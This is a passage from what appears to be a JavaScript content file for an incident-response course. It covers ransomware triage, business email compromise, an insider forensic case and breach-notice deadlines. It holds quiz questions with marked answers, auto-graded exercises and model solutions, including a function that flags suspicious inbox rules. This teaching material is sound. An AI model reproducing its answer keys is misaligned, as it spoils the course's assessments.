          title: 'Correct a server’s clock',
          prompt: 'A server logged a logon at 14:07:50. The domain controller, which keeps true time, logged the same logon at 14:05:20. The server later logged a file upload at 14:20:00. What is the upload’s true time? Type it as HH:MM:SS.',
          answer: '14:17:30',
          accept: ['14:17:30 UTC'],
          hints: [
            'The offset is the trusted time minus the server’s time for the shared event.',
            '14:05:20 − 14:07:50 is −2 minutes 30 seconds: the server runs fast. Take 2:30 off 14:20:00.',
          ],
          solution: 'Offset = 14:05:20 − 14:07:50 = −2:30, so the server runs 2 minutes 30 seconds fast. Upload: 14:20:00 − 2:30 = 14:17:30.',
          after: 'Write the offset, and the shared event you found it from, in your notes. Another examiner must be able to redo it.',
        },
      },
      {
        say: 'Last, a common language. MITRE ATT&CK is a free public catalog of attacker techniques, each with an ID.',
        board: {
          title: 'MITRE ATT&CK, a few techniques',
          lines: [
            'T1110 Brute Force',
            'T1078 Valid Accounts',
            'T1136 Create Account',
            'T1053 Scheduled Task/Job',
          ],
        },
      },
      { say: 'Tag each timeline step with its technique. Another team reads it at a glance, and you can see which defense would have caught each step.' },
      { say: 'Two classic mistakes. Mixing time zones without converting. And reading "after" as "because": two events close in time may not be linked.' },
      { say: 'Before you share a timeline, check every row has a source: which log, which machine, which line. A row with no source is a guess, so label it.' },
      {
        check: {
          ask: 'A timeline row says "02:50 attacker probably plugged in a USB stick". No log shows it. What should you do?',
          replies: ['Delete the timeline', 'Write a log line to support it', 'Keep it, clearly marked as an unconfirmed guess with no source'],
          right: 2,
          why: 'Guesses can guide the search, but a reader must see which rows are proved. Label it, and say what evidence would confirm or rule it out.',
        },
      },
      {
        explain: {
          ask: 'In your own words: what is pivoting, and how do you know when to stop?',
          look: ['indicator', 'search', 'new', 'scope'],
          model: 'Pivoting is searching every log for an indicator you know, such as an address or account, and using what you find as new indicators. You stop when a full pass turns up nothing new, which means the scope has stopped growing.',
        },
      },
      { pause: PAUSE },
    ],
    recap: [
      'Pivot in a loop: search for what you know, add what you find, and stop when a pass finds nothing new.',
      'Find a clock’s offset from one event two machines logged, trusting the synced one, and correct every stamp.',
      'Tag steps with MITRE ATT&CK IDs so other teams can read them and see which defenses failed.',
      'Every row needs a source. Label guesses, and never read "after" as "because".',
    ],
    words: [
      { term: 'pivoting', means: 'using one indicator to search for the next, until the scope stops growing' },
      { term: 'clock offset', means: 'how far a machine’s clock is from true time, found from a shared event' },
      { term: 'MITRE ATT&CK', means: 'a free public catalog of attacker techniques, each with an ID' },
      { term: 'technique ID', means: 'an ATT&CK label such as T1110, Brute Force' },
      { term: 'service account', means: 'an account used by a program rather than a person, often with wide access' },
    ],
    homework: {
      deed: 'Build a sourced six-row timeline of your own day',
      how: '1. Check your computer’s clock against time.gov and write the offset. 2. Using your own records, build a six-row timeline of yesterday: browser history, sent email times, photo times, a sign-in on your account’s security page. 3. Give each row its time, what happened, and its source. 4. Mark any row you are guessing at.',
      link: 'https://time.gov',
    },
  },

  // ═════════════════════════════════════════════ Unit 3 · On the Job (9–12)

  // ───────────────────────────────────────────────────────────── Lesson 9
  {
    id: 'cyb302-9',
    title: 'On the Job: A Ransomware Call at a Dental Office',
    minutes: 14,
    goals: [
      'Run the first hours of a ransomware case with named roles',
      'Know who to call early: the insurer, a lawyer, law enforcement',
      'Tell a small business’s staff plainly what to do today',
    ],
    steps: [
      {
        say: 'Unit 3 is the job as it is done. Your phone rings at 7:10 a.m. A dental office: nobody can open patient charts, and every screen shows a ransom note.',
        board: {
          title: 'CYB 302 · Lesson 9: A ransomware call',
          lines: [
            'The client: a twelve-person dental office',
            'Roles: lead, scribe, communications, technical',
            'Who to call: insurer, lawyer, the FBI',
            'The first hours, and the staff update',
          ],
        },
      },
      {
        say: 'Even with three people, name the roles out loud. The lead does not type commands. Someone must hold the whole picture.',
        board: {
          title: 'Roles on an incident',
          lines: [
            'Incident lead: decides and sets priorities',
            'Scribe: writes down every action and its time',
            'Communications: staff, patients, partners',
            'Technical: contain, collect evidence, rebuild',
          ],
        },
      },
      { say: 'Many small businesses carry cyber insurance. Call the insurer’s hotline early: policies often require it, and may pick the response firm and lawyers.' },
      { say: 'Bring in a lawyer early too. Work done at a lawyer’s direction may be protected by privilege, and the lawyer steers the legal duties.' },
      {
        check: {
          ask: 'Who should normally decide whether to pay a ransom?',
          replies: ['The first technician on site', 'Leadership, with the lawyer and insurer, after checking backups and sanctions', 'Whoever the attackers write to'],
          right: 1,
          why: 'Paying is a business and legal decision. In the U.S., paying a group on a sanctions list can itself be illegal, and the FBI advises against paying. Check the backups first.',
        },
      },
      {
        say: 'Here is the first hour. Notice that nothing on this list destroys evidence.',
        board: {
          title: 'Hour one at the dental office',
          lines: [
            'Disconnect affected machines; leave them on',
            'Shut remote access (VPN, Remote Desktop) until scoped',
            'Photograph the ransom note; do not reply to it',
            'Check backups: offline? untouched? restorable?',
          ],
        },
      },
      {
        lab: {
          title: 'Work the dental office’s first hour',
          at: 2,
          intro: 'To the watch wall. Zeke has the office’s screens and logs up. You are the incident lead. Make the first calls.',
          steps: [
            {
              do: 'Read the remote access log',
              see: 'The office’s Remote Desktop port is open to the internet. At 01:58 the account frontdesk logged in from 203.0.113.44 after about 300 failed tries.',
            },
            {
              do: 'Check the backups',
              see: 'The backup drive was plugged into the server all night, and it is encrypted too. A cloud backup from two nights ago, in a separate account, is untouched.',
            },
            {
              do: 'Choose the first containment',
              ask: 'What do you do first?',
              replies: ['Close Remote Desktop to the internet and disable the frontdesk account', 'Restore the cloud backup onto the server now', 'Email all patients from the office account'],
              right: 0,
              why: 'Close the way in first, or a restore gets encrypted again. Restore comes after scoping, onto rebuilt machines. The office email may be watched.',
            },
            {
              do: 'Brief the office manager',
              ask: 'What do you tell her at 8 a.m.?',
              replies: ['Everything is fine; open as usual', 'What we know, what we don’t, and the next update at 10', 'Nothing until the case is closed'],
              right: 1,
              why: 'Plain facts, honest gaps and a set time for the next update keep people calm and stop rumors. Silence or false comfort costs trust.',
            },
          ],
          record: 'In your own words: why did the plugged-in backup fail, and what kind of backup survived?',
          after: 'That is the lesson of most ransomware cases: a backup the attacker can reach is not a backup.',
        },
      },
      { say: 'Ransomware groups often steal data before they encrypt it, then threaten to publish it. So "we have backups" does not end the case.' },
      { say: 'Ask the scribe to start the log now: every call, every decision, every machine touched, with the time. It becomes the timeline of your response.' },
      {
        check: {
          ask: 'The cloud backup restores everything, but the logs show patient files were copied out first. Is the case over?',
          replies: ['Yes, everything is restored', 'No: stolen data may require breach notices, and the lawyer must decide', 'Yes, if the ransom is paid'],
          right: 1,
          why: 'Restoring fixes availability, not confidentiality. Copied patient data may be a reportable breach, and that is a legal decision made with the facts you collect.',
        },
      },
      {
        say: 'A dental office holds health records, so in the U.S. HIPAA applies. That brings its own reporting rules.',
        board: {
          title: 'Who else may need to know',
          lines: [
            'Lawyer and insurer: first',
            'FBI: an IC3 report, or the local field office',
            'Patients and HHS: HIPAA breach rules',
            'Vendors: the dental software, the card processor',
          ],
        },
      },
      { say: 'U.S. health regulators presume ransomware on patient data is a breach, unless a documented assessment shows a low chance it was compromised.' },
      { say: 'Downtime has a cost, and leaders decide faster when you put a number on it.' },
      { say: 'Rebuilding is not free either: new installs, restored data, checks, and staff time. Name those costs too, so leaders see the whole bill.' },
      {
        solve: {
          title: 'The cost of the days closed',
          prompt: 'The dental office books 40 appointments a day at an average of $180 each. It will be closed 2.5 days while machines are rebuilt. How much revenue is lost?',
          answer: 18000,
          unit: 'dollars',
          hints: [
            'First find one day’s revenue: 40 × $180.',
            'One day is $7,200. Multiply by 2.5.',
          ],
          solution: '40 × $180 = $7,200 a day. $7,200 × 2.5 = $18,000 in lost bookings, before the cost of the rebuild itself.',
          after: 'Put that beside the cost of an offline backup and a closed Remote Desktop port. That is how security gets funded.',
        },
      },
      { say: 'Last, the people. Staff need to know what to do today, in plain words, not a technical briefing. Write the 10 a.m. update.' },
      {
        code: {
          title: 'Write the update to staff',
          kind: 'write',
          prompt: 'Write the 10 a.m. message to the office’s staff. Facts: ransomware locked the office computers at about 2 a.m.; patient charts are unavailable; the office is closed today and tomorrow; staff must not turn on office computers or use the office email; reach Maria, the office manager, by phone or text; next update at 2 p.m.',
          starter: 'We got hacked. Nobody knows anything. Will update later.',
          tests: [
            { name: 'Between 50 and 130 words', words: [50, 130] },
            { name: 'Says the office is closed', uses: 'clos(ed|ing)', flags: 'i' },
            { name: 'Tells staff not to use the office computers', uses: "(do not|don['’]t)[^.]*computer", flags: 'i' },
            { name: 'Says how to reach Maria (phone, call or text)', uses: 'phone|call|text', flags: 'i' },
            { name: 'Gives the next update time', uses: '2 ?p\\.?m|14:00', flags: 'i' },
            { name: 'No blame words', lacks: '\\b(careless|lazy|stupid|fault|idiot)\\b', flags: 'i' },
          ],
          hints: [
            'Open with what happened and what it means for today: the charts and the closure.',
            'Then the instructions: what not to touch, how to reach Maria, and when the next update comes.',
          ],
          solution: 'Good morning, everyone. At about 2 a.m. ransomware locked the office computers, and patient charts are not available. The office will be closed today and tomorrow while we rebuild. Please do not turn on any office computer, and do not use the office email account. If you need anything, call or text Maria on her phone. We will send the next update at 2 p.m. today.',
          review: 'Plain words, what happened and what it means, clear instructions, a contact and a time for the next update. No blame, no jargon.',
          after: 'Short, calm and useful. Every person who reads it knows what to do.',
        },
      },
      {
        note: {
          prompt: 'List the four incident roles, and who would fill each one in a team of three.',
          example: 'Lead and communications: the office manager and me · scribe: ... · technical: ...',
        },
      },
      { pause: PAUSE },
    ],
    recap: [
      'Name the roles even in a tiny team: lead, scribe, communications, technical.',
      'Call the insurer and a lawyer early. Paying a ransom is a leadership and legal decision, never step one.',
      'Close the way in before restoring, and restore only from backups the attacker could not reach.',
      'Stolen data can make a restored case a reportable breach. Tell staff plainly what to do and when the next update is.',
    ],
    words: [
      { term: 'incident lead', means: 'the person who decides and sets priorities during an incident' },
      { term: 'scribe', means: 'the person who records every action and its time during an incident' },
      { term: 'double extortion', means: 'ransomware that steals data and encrypts it, then threatens to publish' },
      { term: 'privilege', means: 'legal protection that can keep work done for a lawyer confidential' },
      { term: 'offline backup', means: 'a backup the attacker cannot reach from the network, such as a separate account or unplugged drive' },
      { term: 'IC3', means: 'the FBI’s Internet Crime Complaint Center, where U.S. cybercrime is reported' },
    ],
    homework: {
      deed: 'Make an incident contact card for a small business or club you know',
      how: 'With the owner’s or leader’s OK (or for a business you invent). 1. List who to call: the bank’s fraud line, the email provider’s support, the insurer if any, a lawyer, ic3.gov and the local FBI field office, the police non-emergency line. 2. Write each number from its official site. 3. Name who plays each of the four roles. 4. Print it, and keep a copy off the computer.',
      link: 'https://www.ic3.gov',
    },
  },

  // ───────────────────────────────────────────────────────────── Lesson 10
  {
    id: 'cyb302-10',
    title: 'On the Job: Business Email Compromise',
    minutes: 13,
    goals: [
      'Act in the right order when a fraudulent wire has gone out',
      'Investigate a mailbox: sign-ins, inbox rules, forwarding and app access',
      'Close the account and fix the payment process that let it happen',
    ],
    steps: [
      {
        say: 'A new client. A clerk at a 30-person builder paid a supplier’s $48,000 invoice to a new bank account. The real supplier never got it.',
        board: {
          title: 'CYB 302 · Lesson 10: Email compromise',
          lines: [
            'The case: a fake invoice paid by wire',
            'Money first: the bank, then IC3',
            'Sign-in logs and inbox rules',
            'Close the account; fix the process',
          ],
        },
      },
      { say: 'This is business email compromise. The FBI counts it among the costliest cybercrimes in the U.S. It usually starts with one stolen email password.' },
      {
        say: 'Here the order is different from other cases. The money moves first, so you do too.',
        board: {
          title: 'Money first',
          lines: [
            'Call the bank’s fraud line now and ask for a recall',
            'Report at ic3.gov the same day',
            'The sooner you report, the better the chance',
            'Then investigate the mailbox',
          ],
        },
      },
      { say: 'The FBI’s Recovery Asset Team works with banks to freeze fraudulent wires, but only when the report comes fast: hours or a few days, not weeks.' },
      {
        check: {
          ask: 'The fake wire went out yesterday afternoon. What is the very first call?',
          replies: ['The email provider', 'The supplier, to ask for patience', 'The bank’s fraud department, to try to recall the wire', 'Nobody until the mailbox is fully examined'],
          right: 2,
          why: 'Every hour lowers the chance of getting the money back. Call the bank and file at ic3.gov first. The mailbox will still be there in an hour; the money may not.',
        },
      },
      {
        say: 'Now the mailbox. Microsoft 365 and Google Workspace both keep the records you need, if you know where to look.',
        board: {
          title: 'Where to look in the mailbox',
          lines: [
            'Sign-in logs: places, devices, MFA prompts',
            'Inbox rules: moving, deleting, forwarding',
            'The audit log: who read or sent what',
            'App access: third-party apps granted consent',
          ],
        },
      },
      { say: 'Attackers love inbox rules. A rule that moves any email with "invoice" or "payment" to an obscure folder hides the real supplier’s replies.' },
      { say: 'Another favorite: forwarding all mail to an outside address, so they keep reading even after the password changes.' },
      {
        check: {
          ask: 'You changed the clerk’s password and signed her out everywhere. The attacker still sees her new mail. Why?',
          replies: ['A forwarding rule still sends copies to an outside address', 'Passwords take a day to change', 'The bank is reading it', 'Her phone was not signed out'],
          right: 0,
          why: 'A rule runs on the server whatever the password is. Remove rules and forwarding, and check app consents, which can also keep access without a password.',
        },
      },
      { say: 'On your slate: check a mailbox’s rules the way a responder does, and flag the ones an attacker would write.' },
      {
        code: {
          title: 'Flag the attacker’s inbox rules',
          kind: 'js',
          prompt: 'Each rule is `{ name, forwardTo, action, keywords }`: `forwardTo` is an address or `null`, `action` is `\'move\'`, `\'delete\'` or `\'none\'`, and `keywords` is a list of words the rule matches.\n\nWrite `suspicious(rules, domain)`. It returns an ARRAY of the names of rules that either forward to an address that does not end in `\'@\' + domain` (ignore upper and lower case), or move or delete mail whose keywords include `invoice`, `payment`, `wire` or `bank` (any case, anywhere in the word). Keep the rules’ order.',
          starter: `const rules = [
  { name: 'Newsletters', forwardTo: null, action: 'move', keywords: ['newsletter'] },
  { name: '..', forwardTo: null, action: 'move', keywords: ['Invoice', 'payment'] },
  { name: 'Backup', forwardTo: 'jo.ramos.mail@example.net', action: 'none', keywords: [] },
  { name: 'To Pat', forwardTo: 'pat@hartwell.example', action: 'none', keywords: [] },
];

function suspicious(rules, domain) {
  // forwarding outside the domain, or hiding money words

  return [];
}

console.log(suspicious(rules, 'hartwell.example'));
`,
          tests: [
            { name: 'the hidden-invoice rule and the outside forward are flagged', run: "suspicious(rules, 'hartwell.example')", expect: ['..', 'Backup'] },
            { name: 'forwarding inside the company in capitals is fine', run: "suspicious([{ name: 'A', forwardTo: 'PAT@HARTWELL.EXAMPLE', action: 'none', keywords: [] }], 'hartwell.example')", expect: [] },
            { name: 'a look-alike domain is outside', run: "suspicious([{ name: 'B', forwardTo: 'pay@hartwel1.example', action: 'none', keywords: [] }], 'hartwell.example')", expect: ['B'] },
            { name: 'a rule deleting wire mail is flagged', run: "suspicious([{ name: 'C', forwardTo: null, action: 'delete', keywords: ['Wire transfer'] }], 'hartwell.example')", expect: ['C'] },
            { name: 'a money word with no action is not flagged', run: "suspicious([{ name: 'D', forwardTo: null, action: 'none', keywords: ['bank'] }], 'hartwell.example')", expect: [] },
            { name: 'no rules, nothing flagged', run: "suspicious([], 'hartwell.example')", expect: [] },
          ],
          hints: [
            'Use `rules.filter(…).map((r) => r.name)`. Test each rule for two things and keep it if either holds.',
            'Forwarding out: `r.forwardTo && !r.forwardTo.toLowerCase().endsWith(\'@\' + domain.toLowerCase())`. Money words: `/invoice|payment|wire|bank/i.test(k)` for some keyword `k`.',
            'Hiding: `r.action !== \'none\' && r.keywords.some((k) => /invoice|payment|wire|bank/i.test(k))`. Return the names of the rules where `out || hiding`.',
          ],
          solution: `const rules = [
  { name: 'Newsletters', forwardTo: null, action: 'move', keywords: ['newsletter'] },
  { name: '..', forwardTo: null, action: 'move', keywords: ['Invoice', 'payment'] },
  { name: 'Backup', forwardTo: 'jo.ramos.mail@example.net', action: 'none', keywords: [] },
  { name: 'To Pat', forwardTo: 'pat@hartwell.example', action: 'none', keywords: [] },
];

function suspicious(rules, domain) {
  const money = /invoice|payment|wire|bank/i;
  return rules
    .filter((r) => {
      const out = Boolean(r.forwardTo) &&
        !r.forwardTo.toLowerCase().endsWith('@' + domain.toLowerCase());
      const hiding = r.action !== 'none' && r.keywords.some((k) => money.test(k));
      return out || hiding;
    })
    .map((r) => r.name);
}

console.log(suspicious(rules, 'hartwell.example'));
`,
          after: 'A rule named ".." moving invoices out of sight is exactly what real BEC cases look like. Short, odd names are a tell.',
        },
      },
      {
        say: 'Then close the account properly. Changing the password alone leaves the attacker’s doors open.',
        board: {
          title: 'Closing the account',
          lines: [
            'Reset the password; sign out all sessions',
            'Delete the attacker’s rules and forwarding',
            'Turn on MFA with an app or a security key',
            'Review app consents and recent sent mail',
          ],
        },
      },
      { say: 'Then fix the process, not just the account. Any change to a supplier’s bank details is confirmed by phone, at a number already on file.' },
      { say: 'That one rule stops most of these losses, because the attacker controls the email but not the supplier’s real phone.' },
      { say: 'Write it up for the owner that week: what happened, where the money stands, what you closed, and the one process change.' },
      {
        explain: {
          ask: 'In your own words: why does a phone call to a known number stop most invoice fraud, even when email is compromised?',
          look: ['phone', 'number on file', 'email', 'attacker'],
          model: 'The attacker controls the email, so anything asked or confirmed by email can be faked. A call to a number already on file reaches the real supplier, who can say they never changed their bank details.',
        },
      },
      { pause: PAUSE },
    ],
    recap: [
      'When money has moved, call the bank’s fraud line and file at ic3.gov first. Hours matter.',
      'Read the sign-in logs, inbox rules, forwarding, the audit log and app consents.',
      'Close the account fully: password, sessions, rules, forwarding, MFA and app access.',
      'Fix the process: confirm bank-detail changes by phone, at a number already on file.',
    ],
    words: [
      { term: 'business email compromise', means: 'fraud in which a stolen or faked mailbox tricks staff into paying an attacker' },
      { term: 'inbox rule', means: 'a mailbox setting that moves, deletes or forwards mail automatically' },
      { term: 'wire recall', means: 'a bank’s request to reverse or freeze a wire transfer' },
      { term: 'app consent', means: 'permission a user gives a third-party app to reach their mailbox or files' },
      { term: 'out-of-band verification', means: 'confirming a request through a different channel, such as a phone call' },
    ],
    homework: {
      deed: 'Audit your own email account: sign-ins, rules, forwarding, apps',
      how: 'Your own account only. 1. Open its security page and read the recent sign-ins and devices; note any you do not know. 2. Open settings and list every filter or rule and any forwarding address. 3. List the third-party apps with access. 4. Remove anything you do not use or recognize, and turn on MFA if it is off. 5. Write what you found and what you changed.',
    },
  },

  // ───────────────────────────────────────────────────────────── Lesson 11
  {
    id: 'cyb302-11',
    title: 'On the Job: The Departing Employee Case',
    minutes: 14,
    goals: [
      'Confirm your authority before you examine anything in an insider case',
      'Find the traces of files copied to USB or uploaded on the way out',
      'Write a findings statement that sticks to the facts',
    ],
    steps: [
      {
        say: 'A request from HR. A sales engineer resigned on Friday to join a rival. HR asks: did he take customer files on the way out?',
        board: {
          title: 'CYB 302 · Lesson 11: An insider case',
          lines: [
            'The request comes from HR and legal',
            'Authority first: whose device, what policy',
            'USB, cloud and email traces',
            'A findings statement that sticks to facts',
          ],
        },
      },
      {
        say: 'First, authority. Is the laptop the company’s? Does policy allow company devices to be examined? Get the request in writing.',
        board: {
          title: 'Authority before access',
          lines: [
            'Company device? Does policy allow a review?',
            'A written request from HR or legal',
            'Personal devices and accounts: lawyers only',
            'Record who authorized it, and when',
          ],
        },
      },
      { say: 'Never look into a personal phone or personal accounts without legal authority, such as consent or a court order. That is for the lawyers.' },
      {
        check: {
          ask: 'HR asks you to log in to the departed employee’s personal Gmail to look for files. What do you do?',
          replies: ['Do it; HR asked', 'Try the password from his work account', 'Decline and refer it to legal: personal accounts need consent or a court order'],
          right: 2,
          why: 'Getting into someone else’s account without authorization can be a crime under the U.S. Computer Fraud and Abuse Act and state laws. It would also taint the case.',
        },
      },
      {
        say: 'Now, where file theft leaves traces on a Windows laptop.',
        board: {
          title: 'Where file copying leaves traces',
          lines: [
            'USB history: device names and serial numbers',
            'LNK files and jump lists: files opened from E:',
            'Cloud sync logs and browser uploads',
            'Email sent to a personal address',
            'Large zip files made near the end',
          ],
        },
      },
      { say: 'Windows keeps a registry key called USBSTOR that lists USB storage devices that have been connected, by make and serial number.' },
      { say: 'Then match the times. A USB drive first connected Thursday at 18:02, and shortcut files for customer spreadsheets opened from drive E: at 18:05.' },
      { say: 'Tools parse these for you: Autopsy is free; Magnet AXIOM and EnCase are paid. Know what each tool reads underneath, so you can explain it.' },
      {
        lab: {
          title: 'Examine the laptop image',
          at: 0,
          intro: 'At the demonstration table. The laptop is imaged, hashed and logged. Let’s open a working copy in Autopsy and look for what HR asked.',
          steps: [
            {
              do: 'Check the working copy’s hash',
              see: 'The working copy’s SHA-256 matches the master’s on the custody form. You write that down before opening anything.',
            },
            {
              do: 'List the USB devices',
              see: 'One device: a SanDisk drive, serial ending 4471, connected Thursday at 18:02 local time and removed at 18:31.',
            },
            {
              do: 'Read the LNK files',
              see: 'Shortcuts show "Customer pricing.xlsx" and "Q3 accounts.xlsx" opened from E:\\ between 18:05 and 18:20. No cloud uploads or personal email are found.',
            },
            {
              do: 'Choose the finding',
              ask: 'Which sentence is a finding you can support?',
              replies: ['He stole the files for the rival', 'Two customer files were opened from a USB drive connected Thursday 18:02–18:31', 'He is clearly dishonest'],
              right: 1,
              why: 'Report what the evidence shows: devices, files, times. Whether it was theft, and why, is for HR and the lawyers to decide.',
            },
          ],
          record: 'In your own words: why is "opened from a USB drive" stronger than "stole"?',
          after: 'Facts with sources. That statement will survive a cross-examination.',
        },
      },
      {
        say: 'Here is what a findings statement holds. Another examiner should be able to repeat your work from it.',
        board: {
          title: 'A findings statement',
          lines: [
            'What was examined, and its hash',
            'What you found, with times and sources',
            'What you looked for and did not find',
            'No guesses about motive',
            'Your method and tools, so it can be repeated',
          ],
        },
      },
      { say: 'Your report may reach court. In U.S. federal courts, a hash-verified copy can be certified as authentic under Federal Rule of Evidence 902(14).' },
      { say: 'Here you are a fact witness: you say what you saw and did. An expert witness may give opinions, and must be accepted as an expert by the court.' },
      { say: 'Keep your working notes. If the case goes to court, the other side may be allowed to see them.' },
      { say: 'If something you find goes beyond the request, such as signs of a crime, stop and tell the lawyer before you go further.' },
      {
        check: {
          ask: 'Why include what you did NOT find in a forensic report?',
          replies: ['To make the report longer', 'It is not needed', 'To seem modest', 'It shows the search was fair and helps a reader weigh the evidence'],
          right: 3,
          why: 'A report that only lists what supports one side looks biased. Saying "no cloud uploads were found" tells the reader how wide you searched.',
        },
      },
      {
        code: {
          title: 'Write the findings statement',
          kind: 'write',
          prompt: 'Write a short findings statement for HR and the lawyer, from the lab’s facts: the image’s SHA-256 matched the master; a SanDisk USB drive, serial ending 4471, was connected Thursday 18:02–18:31; shortcut files show Customer pricing.xlsx and Q3 accounts.xlsx opened from that drive between 18:05 and 18:20; no cloud uploads or email to a personal address were found.',
          starter: 'He clearly stole our files for the rival. He is a thief and should be sued.',
          tests: [
            { name: 'Between 50 and 120 words', words: [50, 120] },
            { name: 'Names the hash check', uses: 'SHA-256|hash', flags: 'i' },
            { name: 'Gives the drive’s serial (4471)', uses: '4471' },
            { name: 'Gives the time it was connected (18:02)', uses: '18:02' },
            { name: 'Says what was not found', uses: 'no evidence|found no|did not find|not find|no cloud', flags: 'i' },
            { name: 'No words about guilt or motive', lacks: '\\b(stole|steal|theft|thief|guilty|dishonest|revenge)\\b', flags: 'i' },
          ],
          hints: [
            'Start with what you examined and the hash check, then the USB drive and its times.',
            'Then the files and their times, then what you searched for and did not find. Leave motive out.',
          ],
          solution: 'I examined a forensic image of the company laptop; its SHA-256 hash matched the master copy. A SanDisk USB drive with serial ending 4471 was connected on Thursday from 18:02 to 18:31 local time. Shortcut files show that Customer pricing.xlsx and Q3 accounts.xlsx were opened from that drive between 18:05 and 18:20. I found no evidence of uploads to cloud storage or of email sent to a personal address.',
          review: 'What was examined and verified, each finding with its time and source, what was not found, and nothing about guilt or motive.',
          after: 'That is the voice of a good examiner: plain, sourced, and fair to both sides.',
        },
      },
      {
        note: {
          prompt: 'Write the five parts of a findings statement in your own words.',
          example: 'what I examined and its hash · what I found, with times · what I did not find · no motive · how I did it',
        },
      },
      { pause: PAUSE },
    ],
    recap: [
      'Authority first: a company device, a policy that allows review, and a written request. Personal accounts are for the lawyers.',
      'USBSTOR, LNK files, jump lists, cloud logs and sent mail show what was copied, and when.',
      'Report facts with sources and what you did not find. Motive is for HR and the lawyers.',
      'Keep your notes; a hash-verified copy can be authenticated in court.',
    ],
    words: [
      { term: 'insider threat', means: 'harm done by someone with legitimate access, such as an employee' },
      { term: 'USBSTOR', means: 'the Windows registry key that lists USB storage devices that were connected' },
      { term: 'LNK file', means: 'a Windows shortcut file, which records the file it pointed to and where it was' },
      { term: 'fact witness', means: 'a witness who tells what they saw and did, without expert opinion' },
      { term: 'expert witness', means: 'a witness the court accepts as an expert, who may give opinions' },
      { term: 'findings statement', means: 'a report of what an examination found, with sources and method' },
    ],
    homework: {
      deed: 'List the USB devices your own computer remembers',
      how: 'On your own computer only, and only reading. Windows: in PowerShell run Get-ItemProperty HKLM:\\SYSTEM\\CurrentControlSet\\Enum\\USBSTOR\\*\\* | Select FriendlyName. Mac: run system_profiler SPUSBDataType (it shows what is plugged in now). 1. List each device you find. 2. Mark which you recognize. 3. Write a three-sentence findings statement about it: what you examined, what you found, what you did not find.',
    },
  },

  // ───────────────────────────────────────────────────────────── Lesson 12
  {
    id: 'cyb302-12',
    title: 'Notices, Tabletops and the Lessons-Learned Review',
    minutes: 14,
    goals: [
      'Give the lawyer the facts needed to decide on breach notices, and know the main deadlines',
      'Run a short tabletop exercise and find a gap before an attacker does',
      'Turn a review into action items with an owner and a date',
    ],
    steps: [
      {
        say: 'The case: an online shop lost customer names, email addresses and order histories. Today is the after: who must be told, and what will change.',
        board: {
          title: 'CYB 302 · Lesson 12: After the incident',
          lines: [
            'Who must be told, and by when',
            'Measure how fast you were',
            'Run a tabletop exercise',
            'Action items with owners and dates',
          ],
        },
      },
      {
        say: 'Deadlines depend on the law, the data and where the people live. Know the main ones, and let the lawyer make the call.',
        board: {
          title: 'Notice deadlines, a few examples',
          lines: [
            'U.S.: every state has a breach law; rules vary',
            'HIPAA: without unreasonable delay, ≤ 60 days',
            'SEC 8-K: 4 business days after it is found material',
            'GDPR (EU data): the regulator within 72 hours',
            'Check your state’s law, with a lawyer',
          ],
        },
      },
      { say: 'Whether a notice is required depends on which data was taken and where the people live. That is a legal decision, made on your facts.' },
      { say: 'Your part is the facts: what data, how many people, which states or countries, when it started, when it was found, and whether it was encrypted.' },
      {
        check: {
          ask: 'A U.S. public company determines on a Monday that a breach is material. When is its Form 8-K due?',
          replies: ['Within 72 hours', 'Within 60 days', 'By Friday: four business days later', 'Only if customers complain'],
          right: 2,
          why: 'The SEC rule asks for the 8-K within four business days of deciding the incident is material. Monday plus four business days is Friday.',
        },
      },
      { say: 'Customers deserve plain words: what happened, what data, what you are doing, and what they can do, such as change a password or watch for phishing.' },
      {
        say: 'Then measure the response itself, across incidents, to see whether the team is getting faster.',
        board: {
          title: 'Measure the response',
          lines: [
            'Mean time to detect: intrusion → detection',
            'Mean time to contain: detection → containment',
            'Look at the slowest case, not only the average',
            'Track them every quarter',
          ],
        },
      },
      {
        solve: {
          title: 'Mean time to contain',
          prompt: 'Your team’s last four incidents took 6, 30, 4 and 12 hours from detection to containment. What is the mean time to contain, in hours?',
          answer: 13,
          unit: 'hours',
          hints: [
            'Add the four times.',
            'They add to 52 hours. Divide by four.',
          ],
          solution: '6 + 30 + 4 + 12 = 52 hours. 52 ÷ 4 = 13 hours. The 30-hour case pulls the mean up, so look at why it was slow.',
          after: 'One slow case can hide in an average. In the review, ask what made the 30-hour case different.',
        },
      },
      { say: 'Practice beats plans on paper. A tabletop is a practice incident talked through around a table, with surprises called injects.' },
      { say: 'You need not write one from nothing. CISA, the U.S. cybersecurity agency, offers free tabletop exercise packages any organization can run.' },
      {
        lab: {
          title: 'Run a tabletop exercise',
          at: 0,
          intro: 'At the demonstration table. We will run ten minutes of a tabletop for the online shop. I read the injects; you respond.',
          steps: [
            {
              do: 'Read inject 1: a customer reports an odd charge',
              see: 'Three more customers write within the hour, all bought last week. The team asks who owns the response. The plan names the IT manager, who is on a plane.',
            },
            {
              do: 'Read inject 2: the payment page has new code',
              see: 'A script added to the checkout page two weeks ago sends card details to an outside site. Nobody reviewed the change, and nothing watches the page for changes.',
            },
            {
              do: 'Decide the first action',
              ask: 'What do you do first?',
              replies: ['Remove the script, keeping a copy of it and the server logs', 'Email every customer tonight', 'Wait for the IT manager to land'],
              right: 0,
              why: 'Stop the harm now and keep the evidence. Customer notices follow once the facts and the legal advice are in. The plan needs a backup owner.',
            },
            {
              do: 'Name the gaps',
              ask: 'Which gap did this tabletop expose?',
              replies: ['Checkout changes go live unreviewed and unwatched, and the plan has no backup owner', 'The firewall is too strict', 'The team meets too often'],
              right: 0,
              why: 'Two gaps: no review or monitoring of the checkout page, and one named owner with no deputy. Both are cheap to fix before a real incident.',
            },
          ],
          record: 'Write one action item from this tabletop, with an owner and a date.',
          after: 'Ten minutes, two real gaps. That is why teams run tabletops twice a year.',
        },
      },
      {
        say: 'After a real incident, hold the lessons-learned meeting within two weeks. Invite the responders and someone from the business.',
        board: {
          title: 'Lessons-learned questions',
          lines: [
            'What happened, and when? (the timeline)',
            'What went well?',
            'What slowed us down, or was missing?',
            'What will we change? An owner and a date for each',
          ],
        },
      },
      {
        check: {
          ask: 'Which is a well-written action item?',
          replies: ['Be more careful', 'Security should improve', 'Blame the developer', 'Review all checkout page changes before release; owner: web lead; due May 30'],
          right: 3,
          why: 'An action item names a specific change, one owner and a date, so it can be checked. The others cannot be done or checked, and blame fixes nothing.',
        },
      },
      { say: 'An action with no owner and no date never happens. Track the items like any other work, and check at the next review that they were done.' },
      { say: 'Then update the IR plan with what you learned. That closes the loop back to phase one, preparation.' },
      { say: 'Share what you can with others in your field, too. Each lesson learned and passed on makes the next attack harder for someone.' },
      {
        explain: {
